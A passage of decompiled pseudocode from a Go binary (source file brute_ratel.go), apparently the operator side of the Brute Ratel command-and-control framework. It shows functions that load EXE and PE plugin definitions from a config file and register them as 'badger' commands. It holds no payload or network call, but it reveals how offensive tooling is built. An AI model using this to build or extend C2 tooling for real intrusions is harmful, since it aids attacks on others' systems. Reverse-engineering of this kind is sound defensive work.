  int v48; // ecx
  int v49; // ebx
  int v50; // edi
  int v51; // esi
  int v52; // r8d
  int v53; // r9d
  int v54; // r10d
  int v55; // r11d
  int v57; // eax
  int v58; // ecx
  int v59; // ebx
  int v60; // edi
  int v61; // esi
  int v62; // r8d
  int v63; // r9d
  int v64; // r10d
  int v65; // r11d
  int v66; // eax
  int v67; // ecx
  int v68; // ebx
  int v69; // edi
  int v70; // esi
  int v71; // r8d
  int v72; // r9d
  int v73; // r10d
  int v74; // r11d
  int v75; // eax
  int v76; // ecx
  int v77; // ebx
  int v78; // edi
  int v79; // esi
  int v80; // r8d
  int v81; // r9d
  int v82; // r10d
  int v83; // r11d
  int v84; // eax
  int v85; // ecx
  int v86; // ebx
  int v87; // edi
  int v88; // esi
  int v89; // r8d
  int v90; // r9d
  int v91; // r10d
  int v92; // r11d
  int v93; // eax
  int v94; // ecx
  int v95; // ebx
  int v96; // edi
  int v97; // esi
  int v98; // r8d
  int v99; // r9d
  int v100; // r10d
  int v101; // r11d
  __int64 v102; // rax
  int v103; // eax
  int v104; // ecx
  int v105; // ebx
  int v106; // edi
  int v107; // esi
  int v108; // r8d
  int v109; // r9d
  int v110; // r10d
  int v111; // r11d
  __int64 v112; // rax
  int v113; // eax
  int v114; // ecx
  int v115; // ebx
  int v116; // edi
  int v117; // esi
  int v118; // r8d
  int v119; // r9d
  int v120; // r10d
  int v121; // r11d
  int v122; // eax
  int v123; // ecx
  int v124; // ebx
  int v125; // edi
  int v126; // esi
  int v127; // r8d
  int v128; // r9d
  int v129; // r10d
  int v130; // r11d
  int v131; // eax
  int v132; // ecx
  int v133; // ebx
  int v134; // edi
  int v135; // esi
  int v136; // r8d
  int v137; // r9d
  int v138; // r10d
  int v139; // r11d
  int v140; // eax
  int v141; // ecx
  int v142; // ebx
  int v143; // edi
  int v144; // esi
  int v145; // r8d
  int v146; // r9d
  int v147; // r10d
  int v148; // r11d
  __int64 v149; // [rsp+38h] [rbp-1D0h]
  RTYPE *v150; // [rsp+40h] [rbp-1C8h]
  RTYPE *v151; // [rsp+48h] [rbp-1C0h]
  RTYPE *v152; // [rsp+50h] [rbp-1B8h]
  RTYPE *v153; // [rsp+58h] [rbp-1B0h]
  RTYPE *v154; // [rsp+60h] [rbp-1A8h]
  RTYPE *v155; // [rsp+68h] [rbp-1A0h]
  os.File *v156; // [rsp+90h] [rbp-178h] BYREF
  __int64 v157; // [rsp+98h] [rbp-170h]
  __int64 v158; // [rsp+A0h] [rbp-168h]
  __int64 v159; // [rsp+A8h] [rbp-160h]
  __int64 v160; // [rsp+B0h] [rbp-158h]
  _QWORD *v161; // [rsp+B8h] [rbp-150h]
  __int64 v162; // [rsp+C0h] [rbp-148h]
  __int64 v163; // [rsp+C8h] [rbp-140h]
  __int64 v164; // [rsp+D0h] [rbp-138h]
  __int64 v165; // [rsp+D8h] [rbp-130h]
  void *v166; // [rsp+E0h] [rbp-128h]
  main.badger_cmd_struct *v167; // [rsp+E8h] [rbp-120h]
  __int64 v168; // [rsp+F0h] [rbp-118h]
  __int128 v169; // [rsp+F8h] [rbp-110h] BYREF
  _QWORD v170[2]; // [rsp+108h] [rbp-100h] BYREF
  __int128 v171; // [rsp+118h] [rbp-F0h]
  _QWORD v172[12]; // [rsp+128h] [rbp-E0h] BYREF
  main.badger_cmd_struct v173; // [rsp+188h] [rbp-80h] BYREF
  __int64 v174; // [rsp+210h] [rbp+8h]
  __int64 v175; // [rsp+210h] [rbp+8h]
  $7172316E8841F4B9F5F0ED1D867C44E0 *v176; // 0:rax.8
  main.badger_cmd_struct *v177; // 0:rax.8
  _2__QWORDs v178; // 0:kr00_16.16
  __QWORD__BYTE v179; // 0:kr10_16.16
  _2__QWORDs v180; // 0:kr20_16.16
  __QWORD__BYTE v181; // 0:kr30_16.16
  __QWORD__BYTE v182; // 0:kr60_16.16
  __QWORD__BYTE v183; // 0:kr70_16.16
  __QWORD__BYTE v184; // 0:kr80_16.16
  __QWORD__BYTE v185; // 0:kr90_16.16
  _2__QWORDs v186; // 0:krA0_16.16
  _2__QWORDs v187; // 0:krB0_16.16
  _2__QWORDs v188; // 0:krC0_16.16
  _2__QWORDs v189; // 0:krD0_16.16
  _4__QWORDs All; // 0:kr40_32.32
  _9__DWORDs v191; // 0:krF0_36.36

  while ( (unsigned __int64)&v156 <= *(_QWORD *)(v1 + 16) )
  {
    v175 = a1;
    runtime.morestack_noctxt(a1);
    a1 = v175;
  }
  v174 = a1;
  memset(v172, 0, sizeof(v172));
  v2 = runtime.mapiterinit(&`RTYPE_map[string]interface {}`, a1, v172);
  while ( v172[0] != 0 )
  {
    if ( *(RTYPE **)v172[1] != &`RTYPE_map[string]interface {}` )
      runtime.panicdottypeE(*(_QWORD *)v172[1], &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
    v149 = *(_QWORD *)(v172[0] + 8LL);
    v158 = *(_QWORD *)v172[0];
    v157 = *(_QWORD *)(v172[1] + 8LL);
    v179 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v157, "file_path", 9);
    v12 = *(RTYPE **)v179._0;
    if ( v179._1 == 0 )
    {
      v140 = main.verbosity_logger((__int64)"register_exe plugin does not have 'file_path' attribute", 55);
      return runtime.deferreturn(v140, v142, v141, v143, v144, v145, v146, v147, v148);
    }
    v161 = *(_QWORD **)(v179._0 + 8LL);
    v152 = v12;
    v13 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v157, "arch", 4);
    if ( *(RTYPE **)v13 != &RTYPE_string )
    {
      v131 = main.verbosity_logger((__int64)"register_exe plugin does not have 'arch' attribute", 50);
      return runtime.deferreturn(v131, v133, v132, v134, v135, v136, v137, v138, v139);
    }
    v14 = *(__int64 **)(v13 + 8);
    if ( v14[1] != 3
      || (*(_WORD *)(v15 = *v14) != 13944 || *(_BYTE *)(v15 + 2) != 52)
      && (*(_WORD *)v15 != 14456 || *(_BYTE *)(v15 + 2) != 54) )
    {
      v122 = main.verbosity_logger((__int64)"register_exe plugin has invalid 'arch' attribute", 48);
      return runtime.deferreturn(v122, v124, v123, v125, v126, v127, v128, v129, v130);
    }
    if ( v152 != &RTYPE_string )
      runtime.panicdottypeE(v152, &RTYPE_string, &`RTYPE_interface {}`);
    v165 = v15;
    v180 = os.OpenFile(*v161, v161[1], 0, 0);
    if ( v180._1 != 0 )
    {
      v188 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(v180._1 + 24LL))(v16);
      v171 = 0;
      v170[0] = v152;
      v170[1] = v161;
      v112 = runtime.convTstring(v188._0, v188._1);
      *(_QWORD *)&v171 = &RTYPE_string;
      *((_QWORD *)&v171 + 1) = v112;
      v187 = fmt.Sprintf("Unable to read %s: %s\n", 22, v170, 2, 2);
      v113 = main.verbosity_logger(v187._0, v187._1);
      return runtime.deferreturn(v113, v115, v114, v116, v117, v118, v119, v120, v121);
    }
    v156 = (os.File *)v180._0;
    v176 = ($7172316E8841F4B9F5F0ED1D867C44E0 *)runtime.newobject(&RTYPE_$7172316E8841F4B9F5F0ED1D867C44E0);
    v176->.F = (uintptr)main.register_exe_commands.func1;
    if ( dword_B89DB0 != 0 )
    {
      v18 = runtime.gcWriteBarrier1();
      v17 = v156;
      *v18 = v156;
    }
    else
    {
      v17 = v156;
    }
    v176->.autotmp_50 = v17;
    v191 = runtime.deferproc();
    if ( v191._0 != 0 )
      return runtime.deferreturn(v191._0, v191._1, v191._2, v191._3, v191._4, v191._5, v191._6, v191._7, v191._8);
    All = io.ReadAll(`go.itab.*os.File,*io.Reader`, v156);
    if ( All._3 != 0 )
    {
      v189 = ((_2__QWORDs (__golang *)(__int64, _QWORD))*(_QWORD *)(All._3 + 24LL))(v19, All._1);
      v171 = 0;
      v170[0] = v152;
      v170[1] = v161;
      v102 = runtime.convTstring(v189._0, v189._1);
      *(_QWORD *)&v171 = &RTYPE_string;
      *((_QWORD *)&v171 + 1) = v102;
      v186 = fmt.Sprintf("Unable to read %s: %s\n", 22, v170, 2, 2);
      v103 = main.verbosity_logger(v186._0, v186._1);
      return runtime.deferreturn(v103, v105, v104, v106, v107, v108, v109, v110, v111);
    }
    v166 = (void *)All._0;
    v20 = (unsigned int)__sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1);
    if ( (_DWORD)v20 != 0 )
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
    v168 = runtime.makemap_small(v20);
    v21 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v168, v165, 3);
    v21[1] = (void *)All._1;
    v21[2] = (void *)All._2;
    if ( dword_B89DB0 != 0 )
    {
      v23 = runtime.gcWriteBarrier2();
      v22 = v166;
      *v23 = v166;
      v23[1] = *v21;
    }
    else
    {
      v22 = v166;
    }
    *v21 = v22;
    v24 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59160, v158, v149);
    if ( dword_B89DB0 != 0 )
    {
      v26 = runtime.gcWriteBarrier2();
      v25 = v168;
      *v26 = (void *)v168;
      v26[1] = *v24;
    }
    else
    {
      v25 = v168;
    }
    *v24 = (void *)v25;
    v27 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v27 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v27);
    v181 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v157, "description", 11);
    v28 = *(RTYPE **)v181._0;
    if ( v181._1 == 0 )
    {
      v93 = main.verbosity_logger((__int64)"register_exe plugin does not have 'description' attribute", 57);
      return runtime.deferreturn(v93, v95, v94, v96, v97, v98, v99, v100, v101);
    }
    v163 = *(_QWORD *)(v181._0 + 8LL);
    v154 = v28;
    v182 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v157, "artifact", 8);
    v29 = *(RTYPE **)v182._0;
    if ( v182._1 == 0 )
    {
      v84 = main.verbosity_logger((__int64)"register_exe plugin does not have 'artifact' attribute", 54);
      return runtime.deferreturn(v84, v86, v85, v87, v88, v89, v90, v91, v92);
    }
    v164 = *(_QWORD *)(v182._0 + 8LL);
    v155 = v29;
    v183 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v157, "mainArgs", 8);
    v30 = *(RTYPE **)v183._0;
    if ( v183._1 == 0 )
    {
      v75 = main.verbosity_logger((__int64)"register_exe plugin does not have 'mainArgs' attribute", 54);
      return runtime.deferreturn(v75, v77, v76, v78, v79, v80, v81, v82, v83);
    }
    v160 = *(_QWORD *)(v183._0 + 8LL);
    v151 = v30;
    v184 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v157, "optionalArg", 11);
    v31 = *(RTYPE **)v184._0;
    if ( v184._1 == 0 )
    {
      v66 = main.verbosity_logger((__int64)"register_exe plugin does not have 'optionalArg' attribute", 57);
      return runtime.deferreturn(v66, v68, v67, v69, v70, v71, v72, v73, v74);
    }
    v159 = *(_QWORD *)(v184._0 + 8LL);
    v150 = v31;
    v185 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v157, "example", 7);
    v32 = *(RTYPE **)v185._0;
    if ( v185._1 == 0 )
    {
      v57 = main.verbosity_logger((__int64)"register_exe plugin does not have 'example' attribute", 53);
      return runtime.deferreturn(v57, v59, v58, v60, v61, v62, v63, v64, v65);
    }
    v162 = *(_QWORD *)(v185._0 + 8LL);
    v153 = v32;
    v33 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v157, "minimumArgCount", 15);
    if ( *(RTYPE **)v33 != &RTYPE_float64 )
    {
      v47 = main.verbosity_logger((__int64)"register_exe plugin does not have 'minimumArgCount' attribute", 61);
      return runtime.deferreturn(v47, v49, v48, v50, v51, v52, v53, v54, v55);
    }
    if ( v154 != &RTYPE_string )
      runtime.panicdottypeE(v154, &RTYPE_string, &`RTYPE_interface {}`);
    if ( v155 != &RTYPE_string )
      runtime.panicdottypeE(v155, &RTYPE_string, &`RTYPE_interface {}`);
    if ( v151 != &RTYPE_string )
      runtime.panicdottypeE(v151, &RTYPE_string, &`RTYPE_interface {}`);
    if ( v150 != &RTYPE_string )
      runtime.panicdottypeE(v150, &RTYPE_string, &`RTYPE_interface {}`);
    if ( v153 != &RTYPE_string )
      runtime.panicdottypeE(v153, &RTYPE_string, &`RTYPE_interface {}`);
    v34 = **(double **)(v33 + 8);
    v35 = *(uint8 **)v163;
    v36 = *(_QWORD *)(v163 + 8);
    v37 = *(uint8 **)v164;
    v38 = *(_QWORD *)(v164 + 8);
    v39 = *(uint8 **)v160;
    v40 = *(_QWORD *)(v160 + 8);
    v41 = *(uint8 **)v159;
    v42 = *(_QWORD *)(v159 + 8);
    v43 = *(_QWORD *)(v162 + 8);
    v44 = *(uint8 **)v162;
    qmemcpy(&v173.description.len, unk_91A008, 112);
    v173.description.str = v35;
    v173.description.len = v36;
    v173.artifact.str = v37;
    v173.artifact.len = v38;
    v173.mainArgs.str = v39;
    v173.mainArgs.len = v40;
    v173.optionalArg.str = v41;
    v173.optionalArg.len = v42;
    v173.example.str = v44;
    v173.example.len = v43;
    v173.minimumArgCount = (__int64)v34;
    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
    v177 = (main.badger_cmd_struct *)runtime.mapassign_faststr(
                                       &`RTYPE_map[string]main.badger_cmd_struct`,
                                       qword_B591D0,
                                       v158,
                                       v149);
    if ( dword_B89DB0 != 0 )
    {
      v167 = v177;
      v45 = runtime.gcWriteBarrier2();
      *v45 = (void *)v174;
      v45[1] = (void *)qword_B591A0;
      runtime.wbMove(&RTYPE_main.badger_cmd_struct, v177, &v173);
      v177 = v167;
    }
    *v177 = v173;
    qword_B591A0 = v174;
    v46 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v46 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v46);
    v169 = 0;
    v11 = runtime.convTstring(v158, v149);
    *(_QWORD *)&v169 = &RTYPE_string;
    *((_QWORD *)&v169 + 1) = v11;
    v178 = fmt.Sprintf("Loaded '%s' command from config file", 36, &v169, 1, 1);
    main.verbosity_logger(v178._0, v178._1);
    v2 = runtime.mapiternext(v172);
  }
  return runtime.deferreturn(v2, v4, v3, v5, v6, v7, v8, v9, v10);
}


/* ---- main.register_exe_commands.func1  @ ./brute_ratel.go:189  ---- */


/* ---- main.register_pe_commands  @ ./brute_ratel.go:252  ---- */
// main.register_pe_commands
__int64 __golang main.register_pe_commands(__int64 a1)
{
  __int64 v1; // r14
  int v2; // eax
  int v3; // ecx
  int v4; // ebx
  int v5; // edi
  int v6; // esi
  int v7; // r8d
  int v8; // r9d
  int v9; // r10d
  int v10; // r11d
  __int64 v11; // rax
  __int64 v12; // rcx
  __int64 v13; // rsi
  __int64 v14; // rax
  void **v15; // rax
  void *v16; // rdx
  void **v17; // r11
  void **v18; // rax
  __int64 v19; // rdx
  void **v20; // r11
  __int64 v21; // rbx
  RTYPE *v22; // rdx
  RTYPE *v23; // rdx
  RTYPE *v24; // rdx
  RTYPE *v25; // rdx
  RTYPE *v26; // rdx
  __int64 v27; // rax
  double v28; // xmm0_8
  uint8 *v29; // r9
  __int64 v30; // r8
  uint8 *v31; // r11
  __int64 v32; // r10
  uint8 *v33; // r13
  __int64 v34; // r12
  uint8 *v35; // rax
  __int64 v36; // r15
  __int64 v37; // rcx
  uint8 *v38; // rdx
  void **v39; // r11
  __int64 v40; // rbx
  int v41; // eax
  int v42; // ecx
  int v43; // ebx
  int v44; // edi
  int v45; // esi
  int v46; // r8d
  int v47; // r9d
  int v48; // r10d
  int v49; // r11d
  int v51; // eax
  int v52; // ecx
  int v53; // ebx
  int v54; // edi
  int v55; // esi
  int v56; // r8d
  int v57; // r9d
  int v58; // r10d
  int v59; // r11d
  int v60; // eax
  int v61; // ecx
  int v62; // ebx
  int v63; // edi
  int v64; // esi
  int v65; // r8d
  int v66; // r9d
  int v67; // r10d
  int v68; // r11d
  int v69; // eax
  int v70; // ecx
  int v71; // ebx
  int v72; // edi
  int v73; // esi
  int v74; // r8d
  int v75; // r9d
  int v76; // r10d
  int v77; // r11d
  int v78; // eax
  int v79; // ecx
  int v80; // ebx
  int v81; // edi
  int v82; // esi
  int v83; // r8d
  int v84; // r9d
  int v85; // r10d
  int v86; // r11d
  int v87; // eax
  int v88; // ecx
  int v89; // ebx
  int v90; // edi
  int v91; // esi
  int v92; // r8d
  int v93; // r9d
  int v94; // r10d
  int v95; // r11d
  __int64 v96; // rax
  int v97; // eax
  int v98; // ecx
  int v99; // ebx
  int v100; // edi
  int v101; // esi
  int v102; // r8d
  int v103; // r9d
  int v104; // r10d
  int v105; // r11d
  __int64 v106; // rax
  int v107; // eax
  int v108; // ecx
  int v109; // ebx
  int v110; // edi
  int v111; // esi
  int v112; // r8d
  int v113; // r9d
  int v114; // r10d
  int v115; // r11d
  int v116; // eax
  int v117; // ecx
  int v118; // ebx
  int v119; // edi
  int v120; // esi
  int v121; // r8d
  int v122; // r9d
  int v123; // r10d
  int v124; // r11d
  __int64 v125; // [rsp+38h] [rbp-1C0h]
  RTYPE *v126; // [rsp+40h] [rbp-1B8h]
  RTYPE *v127; // [rsp+48h] [rbp-1B0h]
  __int64 v128; // [rsp+50h] [rbp-1A8h]
  RTYPE *v129; // [rsp+58h] [rbp-1A0h]
  RTYPE *v130; // [rsp+60h] [rbp-198h]
  RTYPE *v131; // [rsp+68h] [rbp-190h]
  __int64 v132; // [rsp+90h] [rbp-168h] BYREF
  __int64 v133; // [rsp+98h] [rbp-160h]
  __int64 v134; // [rsp+A0h] [rbp-158h]
  __int64 v135; // [rsp+A8h] [rbp-150h]
  _QWORD *v136; // [rsp+B0h] [rbp-148h]
  __int64 v137; // [rsp+B8h] [rbp-140h]
  __int64 v138; // [rsp+C0h] [rbp-138h]
  __int64 v139; // [rsp+C8h] [rbp-130h]
  void *v140; // [rsp+D0h] [rbp-128h]
  main.badger_cmd_struct *v141; // [rsp+D8h] [rbp-120h]
  __int64 v142; // [rsp+E0h] [rbp-118h]
  __int128 v143; // [rsp+E8h] [rbp-110h] BYREF
  _QWORD v144[2]; // [rsp+F8h] [rbp-100h] BYREF
  __int128 v145; // [rsp+108h] [rbp-F0h]
  _QWORD v146[12]; // [rsp+118h] [rbp-E0h] BYREF
  main.badger_cmd_struct v147; // [rsp+178h] [rbp-80h] BYREF
  __int64 v148; // [rsp+200h] [rbp+8h]
  __int64 v149; // [rsp+200h] [rbp+8h]
  $21ED4BE7232E77B012243DBCBE22E34D *v150; // 0:rax.8
  main.badger_cmd_struct *v151; // 0:rax.8
  _2__QWORDs v152; // 0:kr00_16.16
  __QWORD__BYTE v153; // 0:kr10_16.16
  _2__QWORDs v154; // 0:kr20_16.16
  __QWORD__BYTE v155; // 0:kr30_16.16
  __QWORD__BYTE v156; // 0:kr60_16.16
  __QWORD__BYTE v157; // 0:kr70_16.16
  __QWORD__BYTE v158; // 0:kr80_16.16
  __QWORD__BYTE v159; // 0:kr90_16.16
  _2__QWORDs v160; // 0:krA0_16.16
  _2__QWORDs v161; // 0:krB0_16.16
  _2__QWORDs v162; // 0:krC0_16.16
  _2__QWORDs v163; // 0:krD0_16.16
  _4__QWORDs All; // 0:kr40_32.32
  _9__DWORDs v165; // 0:krF0_36.36

  while ( (unsigned __int64)&v132 <= *(_QWORD *)(v1 + 16) )
  {
    v149 = a1;
    runtime.morestack_noctxt(a1);
    a1 = v149;
  }
  v148 = a1;
  memset(v146, 0, sizeof(v146));
  v2 = runtime.mapiterinit(&`RTYPE_map[string]interface {}`, a1, v146);
  while ( v146[0] != 0 )
  {
    if ( *(RTYPE **)v146[1] != &`RTYPE_map[string]interface {}` )
      runtime.panicdottypeE(*(_QWORD *)v146[1], &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
    v125 = *(_QWORD *)(v146[0] + 8LL);
    v133 = *(_QWORD *)v146[0];
    v132 = *(_QWORD *)(v146[1] + 8LL);
    v153 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v132, "file_path", 9);
    if ( v153._1 == 0 )
    {
      v116 = main.verbosity_logger((__int64)"register_pe plugin does not have 'file_path' attribute", 54);
      return runtime.deferreturn(v116, v118, v117, v119, v120, v121, v122, v123, v124);
    }
    if ( *(RTYPE **)v153._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v153._0, &RTYPE_string, &`RTYPE_interface {}`);
    v128 = *(_QWORD *)v153._0;
    v136 = *(_QWORD **)(v153._0 + 8LL);
    v154 = os.OpenFile(*v136, v136[1], 0, 0);
    if ( v154._1 != 0 )
    {
      v162 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(v154._1 + 24LL))(v12);
      v145 = 0;
      v144[0] = v128;
      v144[1] = v136;
      v106 = runtime.convTstring(v162._0, v162._1);
      *(_QWORD *)&v145 = &RTYPE_string;
      *((_QWORD *)&v145 + 1) = v106;
      v161 = fmt.Sprintf("Unable to read %s: %s\n", 22, v144, 2, 2);
      v107 = main.verbosity_logger(v161._0, v161._1);
      return runtime.deferreturn(v107, v109, v108, v110, v111, v112, v113, v114, v115);
    }
    v150 = ($21ED4BE7232E77B012243DBCBE22E34D *)runtime.newobject(&RTYPE_$21ED4BE7232E77B012243DBCBE22E34D);
    v150->.F = (uintptr)main.register_pe_commands.func1;
    if ( dword_B89DB0 != 0 )
      *runtime.gcWriteBarrier1() = (void *)v154._0;
    v150->.autotmp_46 = (`*os.File`)v154._0;
    v165 = runtime.deferproc();
    if ( v165._0 != 0 )
      return runtime.deferreturn(v165._0, v165._1, v165._2, v165._3, v165._4, v165._5, v165._6, v165._7, v165._8);
    All = io.ReadAll(`go.itab.*os.File,*io.Reader`, v154._0);
    if ( All._3 != 0 )
    {
      v163 = ((_2__QWORDs (__golang *)(__int64, _QWORD))*(_QWORD *)(All._3 + 24LL))(v13, All._1);
      v145 = 0;
      v144[0] = v128;
      v144[1] = v136;
      v96 = runtime.convTstring(v163._0, v163._1);
      *(_QWORD *)&v145 = &RTYPE_string;
      *((_QWORD *)&v145 + 1) = v96;
      v160 = fmt.Sprintf("Unable to read %s: %s\n", 22, v144, 2, 2);
      v97 = main.verbosity_logger(v160._0, v160._1);
      return runtime.deferreturn(v97, v99, v98, v100, v101, v102, v103, v104, v105);
    }
    v140 = (void *)All._0;
    v14 = (unsigned int)__sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1);
    if ( (_DWORD)v14 != 0 )
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
    v142 = runtime.makemap_small(v14);
    v15 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v142, "x86x64", 6);
    v15[1] = (void *)All._1;
    v15[2] = (void *)All._2;
    if ( dword_B89DB0 != 0 )
    {
      v17 = runtime.gcWriteBarrier2();
      v16 = v140;
      *v17 = v140;
      v17[1] = *v15;
    }
    else
    {
      v16 = v140;
    }
    *v15 = v16;
    v18 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59168, v133, v125);
    if ( dword_B89DB0 != 0 )
    {
      v20 = runtime.gcWriteBarrier2();
      v19 = v142;
      *v20 = (void *)v142;
      v20[1] = *v18;
    }
    else
    {
      v19 = v142;
    }
    *v18 = (void *)v19;
    v21 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v21 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v21);
    v155 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v132, "description", 11);
    v22 = *(RTYPE **)v155._0;
    if ( v155._1 == 0 )
    {
      v87 = main.verbosity_logger((__int64)"register_pe plugin does not have 'description' attribute", 56);
      return runtime.deferreturn(v87, v89, v88, v90, v91, v92, v93, v94, v95);
    }
    v138 = *(_QWORD *)(v155._0 + 8LL);
    v130 = v22;
    v156 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v132, "artifact", 8);
    v23 = *(RTYPE **)v156._0;
    if ( v156._1 == 0 )
    {
      v78 = main.verbosity_logger((__int64)"register_pe plugin does not have 'artifact' attribute", 53);
      return runtime.deferreturn(v78, v80, v79, v81, v82, v83, v84, v85, v86);
    }
    v139 = *(_QWORD *)(v156._0 + 8LL);
    v131 = v23;
    v157 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v132, "mainArgs", 8);
    v24 = *(RTYPE **)v157._0;
    if ( v157._1 == 0 )
    {
      v69 = main.verbosity_logger((__int64)"register_pe plugin does not have 'mainArgs' attribute", 53);
      return runtime.deferreturn(v69, v71, v70, v72, v73, v74, v75, v76, v77);
    }
    v135 = *(_QWORD *)(v157._0 + 8LL);
    v127 = v24;
    v158 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v132, "optionalArg", 11);
    v25 = *(RTYPE **)v158._0;
    if ( v158._1 == 0 )
    {
      v60 = main.verbosity_logger((__int64)"register_pe plugin does not have 'optionalArg' attribute", 56);
      return runtime.deferreturn(v60, v62, v61, v63, v64, v65, v66, v67, v68);
    }
    v134 = *(_QWORD *)(v158._0 + 8LL);
    v126 = v25;
    v159 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v132, "example", 7);
    v26 = *(RTYPE **)v159._0;
    if ( v159._1 == 0 )
    {
      v51 = main.verbosity_logger((__int64)"register_pe plugin does not have 'example' attribute", 52);
      return runtime.deferreturn(v51, v53, v52, v54, v55, v56, v57, v58, v59);
    }
    v137 = *(_QWORD *)(v159._0 + 8LL);
    v129 = v26;
    v27 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v132, "minimumArgCount", 15);
    if ( *(RTYPE **)v27 != &RTYPE_float64 )
    {
      v41 = main.verbosity_logger((__int64)"register_pe plugin does not have 'minimumArgCount' attribute", 60);
      return runtime.deferreturn(v41, v43, v42, v44, v45, v46, v47, v48, v49);
    }
    if ( v130 != &RTYPE_string )
      runtime.panicdottypeE(v130, &RTYPE_string, &`RTYPE_interface {}`);
    if ( v131 != &RTYPE_string )
      runtime.panicdottypeE(v131, &RTYPE_string, &`RTYPE_interface {}`);
    if ( v127 != &RTYPE_string )
      runtime.panicdottypeE(v127, &RTYPE_string, &`RTYPE_interface {}`);
    if ( v126 != &RTYPE_string )
      runtime.panicdottypeE(v126, &RTYPE_string, &`RTYPE_interface {}`);
    if ( v129 != &RTYPE_string )
      runtime.panicdottypeE(v129, &RTYPE_string, &`RTYPE_interface {}`);
    v28 = **(double **)(v27 + 8);
    v29 = *(uint8 **)v138;
    v30 = *(_QWORD *)(v138 + 8);
    v31 = *(uint8 **)v139;
    v32 = *(_QWORD *)(v139 + 8);
    v33 = *(uint8 **)v135;
    v34 = *(_QWORD *)(v135 + 8);
    v35 = *(uint8 **)v134;
    v36 = *(_QWORD *)(v134 + 8);
    v37 = *(_QWORD *)(v137 + 8);
    v38 = *(uint8 **)v137;
    qmemcpy(&v147.description.len, unk_919F90, 112);
    v147.description.str = v29;
    v147.description.len = v30;
    v147.artifact.str = v31;
    v147.artifact.len = v32;
    v147.mainArgs.str = v33;
    v147.mainArgs.len = v34;
    v147.optionalArg.str = v35;
    v147.optionalArg.len = v36;
    v147.example.str = v38;
    v147.example.len = v37;
    v147.minimumArgCount = (__int64)v28;
    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
    v151 = (main.badger_cmd_struct *)runtime.mapassign_faststr(
                                       &`RTYPE_map[string]main.badger_cmd_struct`,
                                       qword_B591D0,
                                       v133,
                                       v125);
    if ( dword_B89DB0 != 0 )
    {
      v141 = v151;
      v39 = runtime.gcWriteBarrier2();
      *v39 = (void *)v148;
      v39[1] = (void *)qword_B59190;
      runtime.wbMove(&RTYPE_main.badger_cmd_struct, v151, &v147);
      v151 = v141;
    }
    *v151 = v147;
    qword_B59190 = v148;
    v40 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v40 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v40);
    v143 = 0;
    v11 = runtime.convTstring(v133, v125);
    *(_QWORD *)&v143 = &RTYPE_string;
    *((_QWORD *)&v143 + 1) = v11;
    v152 = fmt.Sprintf("Loaded '%s' command from config file", 36, &v143, 1, 1);
    main.verbosity_logger(v152._0, v152._1);
    v2 = runtime.mapiternext(v146);
  }
  return runtime.deferreturn(v2, v4, v3, v5, v6, v7, v8, v9, v10);
}


/* ---- main.register_pe_commands.func1  @ ./brute_ratel.go:261  ---- */


/* ---- main.register_pe_inline_commands  @ ./brute_ratel.go:325  ---- */
// main.register_pe_inline_commands
__int64 __golang main.register_pe_inline_commands(__int64 a1)
{
  __int64 v1; // r14
  int v2; // eax
  int v3; // ecx
  int v4; // ebx
  int v5; // edi
  int v6; // esi
  int v7; // r8d
  int v8; // r9d
  int v9; // r10d
  int v10; // r11d
  __int64 v11; // rax
  __int64 v12; // rcx
  __int64 v13; // rsi
  __int64 v14; // rax
  void **v15; // rax
  void *v16; // rdx
  void **v17; // r11
  void **v18; // rax
  __int64 v19; // rdx
  void **v20; // r11
  __int64 v21; // rbx
  RTYPE *v22; // rdx
  RTYPE *v23; // rdx
  RTYPE *v24; // rdx
  RTYPE *v25; // rdx
  RTYPE *v26; // rdx
  __int64 v27; // rax
  double v28; // xmm0_8
  uint8 *v29; // r9
  __int64 v30; // r8
  uint8 *v31; // r11
  __int64 v32; // r10
  uint8 *v33; // r13
  __int64 v34; // r12
